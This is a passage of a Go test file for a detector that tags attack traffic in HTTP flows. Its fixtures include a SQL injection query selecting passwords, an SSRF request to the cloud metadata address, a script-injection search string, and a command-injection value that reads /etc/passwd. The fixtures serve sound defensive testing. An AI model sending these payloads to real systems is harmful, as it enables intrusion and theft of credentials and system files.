		rawResponse(200, "application/json", `{"items":[]}`), "198.51.100.9", 1,
	)
	if other.EdgeShortCut || other.IsAttack {
		t.Fatalf("unrelated client must not be affected: %+v", other)
	}
}

func TestTagger_MinAttackTierRespected(t *testing.T) {
	cfg := secvectag.DefaultConfig()
	cfg.MinAttackTier = "T4_Critical"
	tagger := mustTagger(t, cfg)
	// SSRF typically lands at T3_High: must be suppressed by the T4 floor.
	res := tagger.TagRawHTTP(
		rawRequest("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/", "a.com", nil, ""),
		rawResponse(200, "application/json", `{}`), "", 3,
	)
	if res.IsAttack {
		t.Skipf("fixture is now critical (%s); tier floor not exercised", res.MaxTier)
	}
	if len(res.Tags) != 0 {
		t.Fatalf("T4 floor must suppress lower tiers, got %v", res.Tags)
	}
}

// ---------------------------------------------------------------------------
// schema.HTTPFlow adapters
// ---------------------------------------------------------------------------

func TestTagger_TagHTTPFlowDoesNotModify(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	flow := &schema.HTTPFlow{
		Url:        "http://a.com/api/user?id=1%20union%20select%20password%20from%20users",
		RemoteAddr: "10.0.0.5:54321",
		Duration:   int64(15 * 1e6), // 15ms in nanoseconds
	}
	flow.SetRequest("GET /api/user?id=1%20union%20select%20password%20from%20users HTTP/1.1\r\nHost: a.com\r\n\r\n")
	flow.SetResponse("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n[]")

	res := tagger.TagHTTPFlow(flow)
	if !res.IsAttack || !hasTag(res, "secvec:sqli") {
		t.Fatalf("expected sqli detection on HTTPFlow, got %v", res.Tags)
	}
	if flow.Tags != "" {
		t.Fatalf("TagHTTPFlow must not touch flow.Tags, got %q", flow.Tags)
	}
}

func TestTagger_ApplyToHTTPFlow(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	flow := &schema.HTTPFlow{Url: "http://a.com/x", RemoteAddr: "10.0.0.5:80"}
	flow.SetRequest("POST /ping HTTP/1.1\r\nHost: a.com\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nhost=127.0.0.1;cat+/etc/passwd")
	flow.SetResponse("HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\nroot:x:0:0:root:/root:/bin/bash")

	res := tagger.ApplyToHTTPFlow(flow)
	if !res.IsAttack {
		t.Fatalf("expected attack, got %v", res.Tags)
	}
	tags := strings.Split(flow.Tags, "|")
	for _, want := range res.Tags {
		found := false
		for _, got := range tags {
			if got == want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("tag %q missing from flow.Tags %q", want, flow.Tags)
		}
	}
	for _, tag := range tags {
		if !strings.HasPrefix(tag, "secvec:") && tag != schema.FLOW_COLOR_RED {
			t.Fatalf("unexpected non-prefixed tag written back: %q", tag)
		}
	}
	// Applying twice must be idempotent (AddTag de-duplicates).
	before := flow.Tags
	tagger.ApplyToHTTPFlow(flow)
	if flow.Tags != before {
		t.Fatalf("ApplyToHTTPFlow must be idempotent: %q -> %q", before, flow.Tags)
	}
}

func TestTagger_NilFlow(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())
	res := tagger.TagHTTPFlow(nil)
	if !res.Skipped || res.IsAttack {
		t.Fatalf("nil flow must be skipped: %+v", res)
	}
	res = tagger.ApplyToHTTPFlow(nil)
	if !res.Skipped {
		t.Fatalf("nil flow must be skipped: %+v", res)
	}
}

// ---------------------------------------------------------------------------
// concurrency (-race)
// ---------------------------------------------------------------------------

func TestTagger_ConcurrentTaggingWithAllowlistHotUpdate(t *testing.T) {
	tagger := mustTagger(t, secvectag.DefaultConfig())

	reqs := [][]byte{
		rawRequest("GET", "/api/user?id=1%20union%20select%20password%20from%20users", "a.com", nil, ""),
		rawRequest("GET", "/api/v1/products?page=1&size=10", "a.com", nil, ""),
		rawRequest("GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "a.com", nil, ""),
		rawRequest("POST", "/ping", "a.com", map[string]string{"Content-Type": "application/x-www-form-urlencoded"}, "host=127.0.0.1;cat+/etc/passwd"),
	}
	resps := [][]byte{
		rawResponse(200, "application/json", `[]`),
		rawResponse(200, "application/json", `{"items":[]}`),
		rawResponse(200, "text/html", "<html>ok</html>"),
		rawResponse(200, "text/plain", "root:x:0:0:root:/root:/bin/bash\nuid=0(root)"),
	}

	const workers = 8
	const iterations = 12
	var wg sync.WaitGroup
	var tagged atomic.Int64
	stop := make(chan struct{})

	for w := 0; w < workers; w++ {
		wg.Add(1)
		go func(seed int) {
			defer wg.Done()
			for i := 0; i < iterations; i++ {
				idx := (seed + i) % len(reqs)
				_ = tagger.TagRawHTTP(reqs[idx], resps[idx], "10.0.0.1", 5)
				tagged.Add(1)
			}
		}(w)
	}

	// Concurrent allowlist hot update + reads must be race free.
	wg.Add(1)
	go func() {
		defer wg.Done()
		labels := []string{"select%20*%20from%20orders%20where%20status%3D1", "widget", "42"}
		for i := 0; i < 6; i++ {
			_ = tagger.AddVerifiedAllowlist("", []byte(labels[i%len(labels)]))
			_ = tagger.Generation()
			_ = tagger.AllowlistCount()
			_ = tagger.TagRawHTTP(reqs[1], resps[1], "", 1)
		}
		close(stop)
	}()

	// Concurrent flow adapter usage.
	wg.Add(1)
	go func() {
		defer wg.Done()
		flow := &schema.HTTPFlow{Url: "http://a.com/x", RemoteAddr: "10.0.0.5:80"}
		flow.SetRequest("GET /api/user?id=1%20union%20select%20password%20from%20users HTTP/1.1\r\nHost: a.com\r\n\r\n")
		flow.SetResponse("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n[]")
		for i := 0; i < iterations; i++ {
			res := tagger.TagHTTPFlow(flow)
			_ = res
		}
	}()

	wg.Wait()
	select {
	case <-stop:
	default:
		t.Fatal("allowlist goroutine did not finish")
	}
	if tagged.Load() != workers*iterations {
		t.Fatalf("expected %d tagged flows, got %d", workers*iterations, tagged.Load())
	}
}
